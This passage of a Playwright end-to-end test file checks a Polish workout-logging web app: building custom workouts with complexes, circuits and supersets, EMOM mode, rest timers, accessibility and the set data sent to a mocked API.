  await p.click('#nav [data-tab="plan"]'); assert.match(await p.textContent('#plan'), /Własny/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
  const off = Object.assign({}, data, { cfg: Object.assign({}, DATA.cfg, { own: false }) });
  const t2 = await page([], false, { data: off });
  await t2.p.goto(base + '?k=kabc'); await t2.p.waitForSelector('.es');
  assert.match(await t2.p.textContent('#main'), /Jeszcze nie masz planu/);
  assert.equal(await t2.p.isVisible('#nav'), false);
  await t2.ctx.close();
});

test('Własny trening: kompleks z dwóch ćwiczeń (jedno „A + B”, powt. „1+2”), rozłączenie, filmy obu części', async () => {
  const calls = [], api = b => b.fn === 'getExNames' ? [['Hammer Curl', 'https://example.test/hc', 'biceps'], ['Pull-up', 'https://example.test/pu', 'plecy; biceps'], ['Plank', '', 'brzuch']] : null;
  const { ctx, p } = await page(calls, false, { data: Object.assign({}, PRO, { cfg: Object.assign({}, PRO.cfg, { own: true }) }), api });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('#nav [data-tab="plan"]'); await p.click('#own-new'); await p.waitForFunction(() => EXN.list.length > 0);
  const add = async n => { await owFill(p, '#ow-q', n); await p.click(`#ow-res .ow-add[data-n="${n}"]`); };
  const type = (sel, v) => owFill(p, sel, v);
  await add('Hammer Curl'); await add('Pull-up'); await add('Plank'); for (const i of [0, 1, 2]) await owOpen(p, i);
  assert.equal((await p.$$('#ow-list [data-link]')).length, 2);                    // pierwsze nie ma poprzedniego
  await owClick(p, '#ow-list [data-tm="2"]'); await owClick(p, '#ow-list [data-link="2"]');
  // ćwiczenia na czas nie łączymy w kompleks: zostaje tylko obwód, więc „⛓ Połącz z poprzednim” łączy od razu (28.11)
  assert.equal(await p.$('#ow-list .ow-ch'), null);
  assert.equal(await p.textContent('#ow-list .ow-gh b'), 'Superseria A · na zmianę');
  await owClick(p, '#ow-list [data-uncirc="A"]');
  const join = async i => { await owClick(p, `#ow-list [data-link="${i}"]`); await owClick(p, `#ow-list [data-join="${i}"]`); };
  await type('#ow-list [data-i="0"][data-f="kg"]', '20');
  await join(1);
  assert.deepEqual(await p.$$eval('#ow-list .ow-it b', b => b.map(x => x.textContent)), ['Hammer Curl + Pull-up', 'Plank']);
  await owOpen(p, 0); assert.match(await p.textContent('#ow-list .ow-it'), /kompleks/);
  assert.equal(await p.inputValue('#ow-list [data-i="0"][data-f="reps"]'), '1+1');
  assert.equal(await p.inputValue('#ow-list [data-i="0"][data-f="kg"]'), '20');
  await owClick(p, '#ow-list [data-split="0"]');                                    // rozłącz i połącz ponownie
  assert.deepEqual(await p.$$eval('#ow-list .ow-it b', b => b.map(x => x.textContent)), ['Hammer Curl', 'Pull-up', 'Plank']);
  await join(1);
  await type('#ow-list [data-i="0"][data-f="reps"]', '3');
  await p.click('#ow-save'); assert.match(await p.textContent('#ow-err'), /powtórzenia każdej części/);
  await type('#ow-list [data-i="0"][data-f="reps"]', '1+2');
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'wlasny-kompleks.png') }); }
  await p.click('#ow-save'); await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.deepEqual(calls.find(c => c.fn === 'addOwnUnit').args[0].exercises, [{ name: 'Hammer Curl + Pull-up', sets: 3, reps: '1+2', kg: '20' }, { name: 'Plank', sets: 3, reps: '30 s', kg: '' }]);
  assert.deepEqual(await p.$$eval('.card[data-card="1"] a.inf', a => a.length), 0);
  await p.click('[data-inf="1"]');                                                // kompleks: filmy części w oknie
  assert.deepEqual(await p.$$eval('#sheet a.inf', a => a.map(x => x.getAttribute('href'))), ['https://example.test/hc', 'https://example.test/pu']);
  await p.click('#sheet [data-close]');
  assert.equal(await p.getAttribute('.set[data-o="1"][data-s="1"] .reps', 'placeholder'), '3');     // 1+2 = 3 powtórzenia w serii
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.waitForTimeout(80);
  assert.deepEqual((({ order, set, name, kg, reps }) => ({ order, set, name, kg, reps }))(lastSet(calls)), { order: 1, set: 1, name: 'Hammer Curl + Pull-up', kg: 20, reps: 3 });
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// --- obwód / superseria ---
const CIRC = (() => {
  const R = (o, name, x) => Object.assign({ week: 1, day: 'T1', title: 'FBW', date: '2026-10-06', order: o, name, prio: 'B', sets: 2, reps: '10', pct: null, kg: 20, rpe: 8, note: '', extra: 0, drop: 0, group: '', block: 'B1', swaps: [] }, x || {});
  return Object.assign({}, PRO, { plan: [R(1, 'Przysiad', { prio: 'A' }), R(2, 'Pompki', { circuit: 'A', kg: '' }), R(3, 'Wiosłowanie hantlem', { circuit: 'A' }), R(4, 'Plank', { circuit: 'A', reps: '30 s', kg: '' }), R(5, 'Hammer Curl')] });
})();

for (const scheme of ['light', 'dark']) test(`Obwód ${scheme}: ramka A1–A3, „Teraz / Potem”, przerwa dopiero po rundzie, zapis serii bez zmian`, async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: CIRC, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  assert.deepEqual(await p.$$eval('.grp .card', c => c.map(x => x.dataset.card + ':' + x.querySelector('.gl').textContent)), ['2:A1', '3:A2', '4:A3']);
  assert.equal((await p.$$('.card[data-card="1"] .gl, .card[data-card="5"] .gl')).length, 0);
  assert.equal(await p.textContent('.grp-h b'), 'Obwód A');
  assert.equal(await p.textContent('.grp-r'), 'runda 1 z 2 · przerwa po rundzie');
  assert.equal(await p.textContent('.grp-now'), 'Teraz: A1 · Pompki. Potem A2 · Wiosłowanie hantlem.');
  const now = () => p.$$eval('.set.nowrow', r => r.map(x => x.dataset.o + '/' + x.dataset.s));
  assert.deepEqual(await now(), ['2/1']);
  await p.click('.set[data-o="2"][data-s="1"] .ok'); await p.waitForTimeout(80);
  assert.equal(await p.isHidden('#rest'), true);                                 // w środku rundy bez przerwy
  assert.equal(await p.textContent('.grp-now'), 'Teraz: A2 · Wiosłowanie hantlem. Potem A3 · Plank.');
  assert.deepEqual(await now(), ['3/1']);
  await p.click('.set[data-o="3"][data-s="1"] .ok'); await p.waitForTimeout(80);
  assert.equal(await p.isHidden('#rest'), true);
  assert.equal(await p.textContent('.grp-now'), 'Teraz: A3 · Plank. Potem przerwa.');
  await p.click('.set[data-o="4"][data-s="1"] .ok'); await p.waitForTimeout(80);
  assert.equal(await p.isVisible('#rest'), true);                                // koniec rundy → przerwa 1:30
  assert.equal(await p.textContent('#rlbl'), 'Przerwa · przed rundą 2');
  assert.match(await p.textContent('#rtime'), /^1:(30|29)$/);
  assert.equal(await p.textContent('.grp-r'), 'runda 2 z 2 · przerwa po rundzie');
  assert.deepEqual(await now(), ['2/2']);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.evaluate(() => document.querySelector('.grp').scrollIntoView()); await p.screenshot({ path: path.join(SCREENS, `obwod-${scheme}.png`), fullPage: true }); }
  await p.click('#rest [data-r="0"]');
  await p.click('.set[data-o="2"][data-s="1"] .ok'); await p.click('.set[data-o="2"][data-s="1"] .ok'); await p.waitForTimeout(80);   // ✓ → ✕ → puste: wraca do A1 w rundzie 1
  assert.equal(await p.textContent('.grp-now'), 'Teraz: A1 · Pompki. Potem przerwa.');
  await p.click('.set[data-o="2"][data-s="1"] .ok');
  for (const o of [2, 3, 4]) { await p.click(`.set[data-o="${o}"][data-s="2"] .ok`); await p.waitForTimeout(60); }
  assert.equal(await p.textContent('.grp-r'), 'zrobione ✓');
  assert.equal(await p.textContent('#rlbl'), 'Przerwa');
  await p.click('#rest [data-r="0"]');
  await p.click('.set[data-o="5"][data-s="1"] .ok'); await p.waitForTimeout(80);   // poza obwodem jak dotąd: przerwa B 1:30 po każdej serii
  assert.equal(await p.textContent('#rlbl'), 'Przerwa');
  const sets = calls.filter(c => c.fn === 'logSet').map(c => c.args[0]);
  assert.deepEqual((({ week, day, order, set, name, reps, kg, done }) => ({ week, day, order, set, name, reps, kg, done }))(sets.find(x => x.order === 4 && x.set === 1)),
    { week: 1, day: 'T1', order: 4, set: 1, name: 'Plank', reps: 30, kg: 'BW', done: true });     // payload serii jak w zwykłym ćwiczeniu (5.12: plan bez kg → BW)
  assert.deepEqual(p.external, []); assert.deepEqual(p.errors, []);
  await ctx.close();
});

for (const scheme of ['light', 'dark']) test(`Obwód na pełnym ekranie ${scheme}: lista z bieżącym ćwiczeniem, ocena zapisuje i prowadzi dalej, przerwa, poprawka, koniec`, async () => {
  const calls = [], { ctx, p } = await page(calls, false, { data: CIRC, scheme }), F = '#emfs ';
  const shot = async n => { if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `obwod-pelny-${n}-${scheme}.png`) }); } };
  const on = () => p.$eval(F + '.gf-i.on', x => x.querySelector('span').textContent + ' ' + x.querySelector('b').textContent);
  const rate = async k => { await p.click(F + `[data-emrate="${k}"]`); await p.clock.runFor(700); };
  await p.clock.install({ time: new Date('2026-10-06T16:00:00') });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.gs-go');
  assert.ok(await p.evaluate(() => { const g = document.querySelector('.grp').getBoundingClientRect(); return [...document.querySelectorAll('.grp .gl')].every(x => x.getBoundingClientRect().left - g.left >= 8); }), 'A1 nie dotyka ramki');
  await p.click('.gs-go');
  assert.equal(await on(), 'A1 Pompki'); assert.match(await p.textContent(F + '.ef-mn'), /Runda 1 z 2potem A2/);
  assert.match(await p.textContent(F + '.gf-i.on'), /masa ciała/); assert.equal((await p.$$(F + '.gf-i')).length, 3);
  assert.deepEqual(await a11y(p), []); await shot('a1');
  await p.click(F + '[data-gfv="reps"][data-d="-1"]'); assert.match(await p.textContent(F + '.gf-i.on'), /9powt\./);
  await p.$eval(F + '[data-emrate="S"]', b => { b.click(); document.querySelector('#emfs [data-emrate="S"]').click(); });   // podwójne dotknięcie nie ocenia A2
  await callsOf(calls, 'logSet', 1); await p.clock.runFor(700); assert.equal(calls.filter(c => c.fn === 'logSet').length, 1);
  const s1 = calls.find(c => c.fn === 'logSet').args[0]; assert.deepEqual([s1.order, s1.set, s1.reps, s1.kg, s1.rpe], [2, 1, 9, 'BW', 8]);
  assert.equal(await on(), 'A2 Wiosłowanie hantlem'); assert.match(await p.textContent(F + '.gf-i.dn'), /✓ BW × 9/);
  await p.click(F + '[data-gfv="kg"][data-d="2.5"]'); assert.match(await p.textContent(F + '.gf-i.on'), /22,5kg/); await shot('a2');
  await rate('L'); assert.equal(await on(), 'A3 Plank');
  await p.click(F + '.gf-stw'); await p.waitForSelector('#stfs'); await p.click('#stfs [data-sw="drop"], #stfs [data-sw="close"]'); assert.ok(await p.$('#emfs'));
  await rate('L');
  assert.equal(await p.$eval('#emfs', e => e.className), 'gf rest'); assert.match(await p.textContent(F + '.ef-clk'), /^1:(30|29)$/);
  assert.match(await p.textContent(F + '.gf-i.nx'), /A1Pompki/); assert.deepEqual(await a11y(p), []); await shot('przerwa');
  await p.click(F + '[data-gfr="15"]'); assert.match(await p.textContent(F + '.ef-clk'), /^1:4\d$/);
  await p.click(F + '.gf-seg [data-gfx="3|1"]'); assert.match(await p.textContent(F + '.ef-mn'), /Poprawiasz/);              // poprawka A2 z rundy 1 w trakcie przerwy
  assert.equal(await p.getAttribute(F + '[data-emrate="L"]', 'aria-pressed'), 'true'); await rate('W');
  assert.equal(await p.$eval('#emfs', e => e.className), 'gf rest');
  assert.equal(calls.filter(c => c.fn === 'logSet').pop().args[0].rpe, 9);
  await p.clock.runFor(110000); assert.equal(await on(), 'A1 Pompki'); assert.match(await p.textContent(F + '.ef-mn'), /Runda 2 z 2/);   // koniec przerwy = następna runda sama
  await rate('L'); await rate('X'); await rate('L');
  await p.waitForSelector('#emfs.end'); assert.match(await p.textContent('#emfs'), /Obwód A zrobiony.*BW × 9\/9.*22,5 kg × 10\/10/s); await shot('koniec');
  await p.click(F + '.ef-ok'); assert.equal(await p.$('#emfs'), null); assert.equal(await p.isHidden('.gs'), true);
  assert.deepEqual(p.errors, []); await ctx.close();
});

test('Obwód „runda co n min”: odpoczynek = reszta czasu rundy, za długa runda = następna od razu, wybór zapamiętany', async () => {
  const calls = [], plan = CIRC.plan.filter(r => r.order !== 4).map(r => Object.assign({}, r, { sets: 3 }));
  const { ctx, p } = await page(calls, false, { data: Object.assign({}, CIRC, { plan }) }), F = '#emfs ';
  const rate = async () => { await p.click(F + '[data-emrate="L"]'); await p.clock.runFor(700); };
  await p.clock.install({ time: new Date('2026-10-06T16:00:00') });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.gs-go');
  await p.click('[data-gsm="every"]'); assert.equal(await p.textContent('.gs-t b'), '3:00');
  await p.click('[data-gsd="-1"]'); await p.click('[data-gsd="-1"]'); assert.equal(await p.textContent('.gs-t b'), '2:00');
  assert.equal(await p.textContent('.grp-r'), 'runda 1 z 3 · co 2:00');
  await p.click('.gs-go'); await p.clock.runFor(40000); assert.match(await p.textContent(F + '.gf-t'), /^1:(19|2\d)$/);
  await rate(); await rate(); assert.match(await p.textContent(F + '.ef-clk'), /^1:1\d$/);
  await p.clock.runFor(82000); assert.match(await p.textContent(F + '.ef-mn'), /Runda 2 z 3następna za 1:5\d/);
  await p.clock.runFor(130000); assert.equal(await p.textContent(F + '.gf-t'), 'zaraz');
  await rate(); assert.match(await p.textContent(F + '.ef-mn'), /Runda 2 z 3/);                       // zegar czeka na ocenę A2
  await rate(); assert.match(await p.textContent(F + '.ef-mn'), /Runda 3 z 3następna za|Runda 3 z 3/); assert.equal(await p.isHidden('#rest'), true);
  await p.reload(); await p.waitForSelector('.gs-go'); assert.equal(await p.textContent('.gs-t b'), '2:00'); assert.equal(await p.getAttribute('[data-gsm="every"]', 'aria-pressed'), 'true');
  assert.deepEqual(p.errors, []); await ctx.close();
});

test('Obwód: superseria z 2 ćwiczeń, tryb PROSTY i „Wszystko jak w planie”; litera przy jednym ćwiczeniu = zwykłe', async () => {
  const calls = [], plan = CIRC.plan.filter(r => r.order !== 4).map(r => r.order === 5 ? Object.assign({}, r, { circuit: 'B' }) : r);
  const { ctx, p } = await page(calls, false, { data: Object.assign({}, CIRC, { cfg: DATA.cfg, plan }) });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  assert.equal(await p.textContent('.grp-h b'), 'Superseria A');
  assert.equal((await p.$$('.grp')).length, 1); assert.equal((await p.$$('.card[data-card="5"] .gl')).length, 0);
  await p.click('[data-all="2"]'); await p.waitForTimeout(100);
  assert.equal(await p.textContent('.grp-now'), 'Teraz: A2 · Wiosłowanie hantlem. Potem przerwa.');
  await p.click('[data-all="3"]'); await p.waitForTimeout(100);
  assert.equal(await p.textContent('.grp-r'), 'zrobione ✓');
  assert.equal(calls.filter(c => c.fn === 'logSet').length, 4);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Własny trening w zakładkach (30.12): puste = „Dodaj ćwiczenia”, licznik, „⋯” przy ćwiczeniu, błąd otwiera zakładkę do poprawki, strzałki, zapis zawsze widoczny', async () => {
  const api = b => b.fn === 'getExNames' ? [['Pompki', '', 'klatka'], ['Plank', '', 'brzuch']] : null;
  for (const scheme of ['light', 'dark']) for (const vp of [{ width: 390, height: 844 }, { width: 820, height: 1180 }]) {
    const { ctx, p } = await page([], false, { scheme, data: Object.assign({}, PRO, { cfg: Object.assign({}, PRO.cfg, { own: true }) }), api });
    await p.setViewportSize(vp);
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
    await p.click('#nav [data-tab="plan"]'); await p.click('#own-new'); await p.waitForFunction(() => EXN.list.length > 0);
    const on = () => p.$eval('[data-owt][aria-selected="true"]', b => b.dataset.owt), inView = () => p.$eval('#ow-save', b => { const r = b.getBoundingClientRect(); return r.top >= 0 && r.bottom <= innerHeight; });
    assert.equal(await on(), 'add'); assert.equal(await p.isHidden('#ow-n'), true); assert.equal(await inView(), true);
    assert.notEqual(await p.evaluate(() => document.activeElement.tagName), 'INPUT');       // otwarcie nie wysuwa klawiatury
    await p.click('#ow-t-list'); assert.match(await p.textContent('#ow-list'), /Jeszcze nic/);
    await p.click('#ow-save'); assert.equal(await on(), 'add'); assert.match(await p.textContent('#ow-err'), /co najmniej jedno/);
    await p.click('#ow-res [data-pkr="klatka"]'); await p.click('#ow-res .ow-add[data-n="Pompki"]');
    assert.equal(await p.isHidden('#ow-err'), true); assert.equal(await p.textContent('#ow-n'), '1'); assert.equal(await on(), 'add');
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.click('#ow-res [data-pkb]'); await p.screenshot({ path: path.join(SCREENS, `kreator-dodaj-${vp.width}-${scheme}.png`) }); }
    await p.focus('#ow-t-add'); await p.press('#ow-t-add', 'ArrowRight'); assert.equal(await on(), 'list');
    assert.equal(await p.evaluate(() => document.activeElement.id), 'ow-t-list');
    assert.equal(await p.$('#ow-list [data-tm]'), null); await p.click('#ow-list [data-op="0"]'); assert.ok(await p.$('#ow-list [data-tm="0"]'));
    await owFill(p, '#ow-list [data-i="0"][data-f="sets"]', '0'); await p.click('#ow-t-add'); await p.click('#ow-save');
    assert.equal(await on(), 'list'); assert.match(await p.textContent('#ow-err'), /wpisz serie/);
    assert.deepEqual(await a11y(p), []);
    if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, `kreator-lista-${vp.width}-${scheme}.png`) });
    await owFill(p, '#ow-list [data-i="0"][data-f="sets"]', '3');
    await p.click('#ow-when'); await p.fill('#ow-date', ''); await p.click('#ow-when'); await p.click('#ow-save');
    assert.match(await p.textContent('#ow-err'), /Wybierz dzień/); assert.equal(await p.isVisible('#ow-date'), true);
    assert.deepEqual(await a11y(p), []); assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});

test('Własny trening: obwód z kreatora (wspólne rundy, A1–A3, rozłączenie), zapis `circuit`, ramka na Treningu, „+ ćwiczenie” zachowuje obwód', async () => {
  const calls = [], api = b => b.fn === 'getExNames' ? [['Pompki', '', 'klatka'], ['Wiosłowanie hantlem', '', 'plecy'], ['Plank', '', 'brzuch'], ['Hammer Curl', '', 'biceps']] : null;
  const { ctx, p } = await page(calls, false, { data: Object.assign({}, PRO, { cfg: Object.assign({}, PRO.cfg, { own: true }) }), api });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('#nav [data-tab="plan"]'); await p.click('#own-new'); await p.waitForFunction(() => EXN.list.length > 0);
  const add = async n => { await owFill(p, '#ow-q', n); await p.click(`#ow-res .ow-add[data-n="${n}"]`); };
  const type = (sel, v) => owFill(p, sel, v);
  // „⛓ Połącz z poprzednim”: przy jednej możliwości (tylko obwód) łączy od razu, przy dwóch otwiera wybór
  const circ = async i => { await owClick(p, `#ow-list [data-link="${i}"]`); if (await p.$(`#ow-list [data-circ="${i}"]`)) await owClick(p, `#ow-list [data-circ="${i}"]`); };
  const names = () => p.$$eval('#ow-list .ow-it b', b => b.map(x => x.textContent));
  for (const n of ['Hammer Curl', 'Pompki', 'Wiosłowanie hantlem', 'Plank']) await add(n);
  await owClick(p, '#ow-list [data-link="2"]');
  assert.deepEqual(await p.$$eval('#ow-list .ow-ch .opt b', b => b.map(x => x.textContent)), ['Kompleks', 'Obwód / superseria']);
  await owClick(p, '#ow-list [data-circ="2"]');
  assert.equal(await p.textContent('#ow-list .ow-gh b'), 'Superseria A · na zmianę');
  await circ(3);                                                                 // trzecie dołącza do tego samego obwodu
  assert.equal(await p.textContent('#ow-list .ow-gh b'), 'Obwód A · na zmianę');
  assert.deepEqual(await names(), ['Hammer Curl', 'A1 · Pompki', 'A2 · Wiosłowanie hantlem', 'A3 · Plank']);
  assert.equal((await p.$$('#ow-list .ow-grp [data-f="sets"]')).length, 0);        // w obwodzie jedno pole „rundy”
  await owClick(p, '#ow-list [data-uncirc="A"]'); assert.deepEqual(await names(), ['Hammer Curl', 'Pompki', 'Wiosłowanie hantlem', 'Plank']);
  await circ(2); await circ(3);
  await type('#ow-list [data-rounds="A"]', '4'); await owClick(p, '#ow-list [data-tm="3"]');
  await type('#ow-list [data-i="2"][data-f="kg"]', '20');
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'wlasny-obwod.png') }); }
  await p.click('#ow-save'); await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.deepEqual(calls.find(c => c.fn === 'addOwnUnit').args[0].exercises, [{ name: 'Hammer Curl', sets: 3, reps: '10', kg: '' },
    { name: 'Pompki', sets: 4, reps: '10', kg: '', circuit: 'A' }, { name: 'Wiosłowanie hantlem', sets: 4, reps: '10', kg: '20', circuit: 'A' }, { name: 'Plank', sets: 4, reps: '30 s', kg: '', circuit: 'A' }]);
  assert.deepEqual(await p.$$eval('.grp .card .gl', c => c.map(x => x.textContent)), ['A1', 'A2', 'A3']);
  assert.equal(await p.textContent('.grp-r'), 'runda 1 z 4 · przerwa po rundzie');
  await p.click('#own-add');                                                     // dopisanie ćwiczenia nie gubi obwodu
  assert.match(await p.textContent('#ow-list'), /Obwód A · na zmianę.*4 rundy.*A1 · Pompki/s);
  await add('Hammer Curl'); await p.click('#ow-save'); await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.deepEqual(calls.filter(c => c.fn === 'addOwnUnit').pop().args[0].exercises.map(e => e.circuit || ''), ['', 'A', 'A', 'A', '']);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Superserie (28.11): „⛓ Połącz z poprzednim” od razu przy jednej możliwości, łączenie z zapisanym, wybór bez decyzji nie zapisuje, „⋯ → Połącz / Rozłącz” po fakcie (setObwod)', async () => {
  const calls = [], api = b => b.fn === 'getExNames' ? [['Muscle Snatch', '', 'nogi'], ['Lat Pulldown', '', 'plecy'], ['Hanging Leg Raise', '', 'brzuch'], ['Plank', '', 'brzuch']] : null;
  const { ctx, p } = await page(calls, false, { data: Object.assign({}, PRO, { cfg: Object.assign({}, PRO.cfg, { own: true }) }), api });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('#nav [data-tab="plan"]'); await p.click('#own-new'); await p.waitForFunction(() => EXN.list.length > 0);
  const add = async n => { await owFill(p, '#ow-q', n); await p.click(`#ow-res .ow-add[data-n="${n}"]`); };
  const names = () => p.$$eval('#ow-list .ow-it b', b => b.map(x => x.textContent));
  await add('Muscle Snatch'); await p.click('#ow-save'); await p.waitForSelector('#sheet', { state: 'hidden' });
  // dopisanie dwóch ćwiczeń do zapisanego treningu: wybór Kompleks / Obwód otwarty, a nie wybrany = komunikat zamiast zapisu bez litery
  await p.click('#own-add'); await add('Lat Pulldown'); await add('Hanging Leg Raise');
  await owClick(p, '#ow-list [data-link="2"]');
  await p.click('#ow-save');
  assert.match(await p.textContent('#ow-err'), /Wybierz, jak połączyć Hanging Leg Raise/);
  assert.equal(calls.filter(c => c.fn === 'addOwnUnit').length, 1);
  await owClick(p, '#ow-list [data-circ="2"]');
  assert.deepEqual(await names(), ['Muscle Snatch', 'A1 · Lat Pulldown', 'A2 · Hanging Leg Raise']);
  await p.click('#ow-save'); await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.deepEqual(calls.filter(c => c.fn === 'addOwnUnit').pop().args[0].exercises.map(e => e.name + ':' + (e.circuit || '')), ['Muscle Snatch:', 'Lat Pulldown:A', 'Hanging Leg Raise:A']);
  assert.equal(await p.textContent('.grp-h b'), 'Superseria A');
  // ćwiczenie na czas za zapisanym: tylko obwód możliwy → jedno dotknięcie łączy, „Rozłącz” przy nowym
  await p.click('#own-add'); await add('Plank'); await owClick(p, '#ow-list [data-tm="3"]');
  await owClick(p, '#ow-list [data-link="3"]');
  assert.equal(await p.textContent('#ow-list .ow-gh b'), 'Obwód A · na zmianę');
  await owClick(p, '#ow-list [data-unlink="3"]');
  assert.deepEqual((await names()).slice(-1), ['Plank']);
  await p.click('#sheet [data-close]'); await p.waitForSelector('#sheet', { state: 'hidden' });
  // po fakcie w karcie: „⋯ → Rozłącz z poprzednim” przy Hanging Leg Raise, potem „Połącz z poprzednim”
  await p.click('.card[data-card="3"] [data-more]');
  assert.match(await p.textContent('#sheet [data-mcirc]'), /Rozłącz z poprzednim/);
  await p.click('#sheet [data-mcirc]'); await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.equal((await p.$$('.grp')).length, 0);
  const sc = calls.filter(c => c.fn === 'setObwod').pop().args[0];
  assert.equal(sc.order, 3); assert.equal(sc.on, false); assert.match(sc.day, /^W\d+$/);
  await p.click('.card[data-card="2"] [data-more]');
  assert.match(await p.textContent('#sheet [data-mcirc]'), /Połącz z poprzednim.*Muscle Snatch/);
  await p.click('#sheet [data-mcirc]'); await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.equal(await p.textContent('.grp-h b'), 'Superseria A');
  assert.equal(calls.filter(c => c.fn === 'setObwod').pop().args[0].on, true);
  await p.click('.card[data-card="1"] [data-more]');                         // pierwsze ćwiczenie: nie ma z czym łączyć
  assert.equal(await p.$('#sheet [data-mcirc]'), null);
  await p.click('#sheet [data-close]');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Skok z Biblioteki (22.12): przyciski biorą go bez ustawień w telefonie, wyjątek w telefonie ma pierwszeństwo', async () => {
  const { ctx, p } = await page([], false, { data: Object.assign({}, PRO, { plan: PRO.plan.map(r => r.order === 1 ? Object.assign({}, r, { step: 1 }) : r) }) });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.step[data-o="1"]');
  const t = () => p.$$eval('.step[data-o="1"] [data-d]', b => b.map(x => x.textContent));
  assert.deepEqual(await t(), ['−2', '−1', '+1', '+2']);
  await p.click('.step[data-o="1"] .skb'); await p.click('#sheet [data-skok="0.5"]');
  assert.deepEqual(await t(), ['−1', '−0,5', '+0,5', '+1']);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('EMOM jako tryb (22.12): przełącznik w kreatorze, „⋯ → Zrób z tego EMOM” z zapisaną serią, nazwa „EMOM …” do poprawy, plan trenera bez opcji', async () => {
  const calls = [], api = b => b.fn === 'getExNames' ? [['Push Jerk', '', 'nogi'], ['Power Snatch from blocks', '', 'nogi']] : null;
  const { ctx, p } = await page(calls, false, { data: Object.assign({}, PRO, { cfg: Object.assign({}, PRO.cfg, { own: true }) }), api });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('.card[data-card="1"] [data-more]'); assert.equal(await p.$('#sheet [data-memom]'), null, 'ćwiczenie z planu trenera'); await p.click('#sheet [data-close]');
  await p.click('#nav [data-tab="plan"]'); await p.click('#own-new'); await p.waitForFunction(() => EXN.list.length > 0);
  const add = async n => { await owFill(p, '#ow-q', n); await p.click(`#ow-res .ow-add[data-n="${n}"]`); };
  await add('Push Jerk'); await owFill(p, '#ow-q', 'EMOM Power Snatch from blocks'); await p.click('#ow-res .ow-new'); await add('Power Snatch from blocks');
  assert.equal(await p.$('#ow-list [data-em="1"]'), null, 'nazwa już z EMOM');
  await owClick(p, '#ow-list [data-em="2"]');
  assert.equal(await p.getAttribute('#ow-list [data-em="2"]', 'aria-pressed'), 'true');
  assert.match(await p.textContent('#ow-list .ow-it:nth-child(3)'), /rundy/);
  assert.equal(await p.$('#ow-list [data-link="2"] >> text=Obwód'), null);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.locator('#ow-list').screenshot({ path: path.join(SCREENS, 'emom-kreator.png') }); }
  await p.click('#ow-save'); await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.deepEqual((await callsOf(calls, 'addOwnUnit', 1))[0].exercises.map(e => e.mode || ''), ['', '', 'EMOM']);
  assert.ok(await p.$('.card[data-card="3"] .emom')); assert.equal(await p.textContent('.card[data-card="3"] .rx .emb'), 'EMOM');
  assert.equal(await p.$('.card[data-card="1"] .emom'), null);
  // w trakcie: zapisana seria zostaje, karta dostaje zegar
  await p.fill('.set[data-o="1"][data-s="1"] .kg', '60'); await p.click('.set[data-o="1"][data-s="1"] .lt'); await p.click('.rate [data-q="L"]'); await callsOf(calls, 'logSet', 1);
  await p.click('.card[data-card="1"] [data-more]'); assert.match(await p.textContent('#sheet [data-memom]'), /Zrób z tego EMOM/);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, 'emom-wiecej.png') });
  await p.click('#sheet [data-memom]'); await p.waitForSelector('.card[data-card="1"] .emom');
  const a = (await callsOf(calls, 'setEmom', 1))[0]; assert.deepEqual([a.order, a.on], [1, true]); assert.match(a.day, /^W\d+$/);
  assert.equal(await p.getAttribute('.set[data-o="1"][data-s="1"]', 'data-st'), 'ok'); assert.equal(await p.inputValue('.set[data-o="1"][data-s="1"] .kg'), '60');
  if (process.env.SCREENS !== '0') await p.locator('.card[data-card="1"]').screenshot({ path: path.join(SCREENS, 'emom-karta.png') });
  await p.click('.card[data-card="1"] [data-more]'); assert.match(await p.textContent('#sheet [data-memom]'), /Zwykłe serie/);
  await p.click('#sheet [data-memom]'); await p.waitForSelector('.card[data-card="1"] .emom', { state: 'detached' });
  assert.equal((await callsOf(calls, 'setEmom', 2))[1].on, false);
  // dawny sposób: nazwa „EMOM …” → nazwa z bazy, EMOM zostaje
  await p.click('.card[data-card="2"] [data-more]'); assert.match(await p.textContent('#sheet [data-memom]'), /Popraw nazwę: Power Snatch from blocks/);
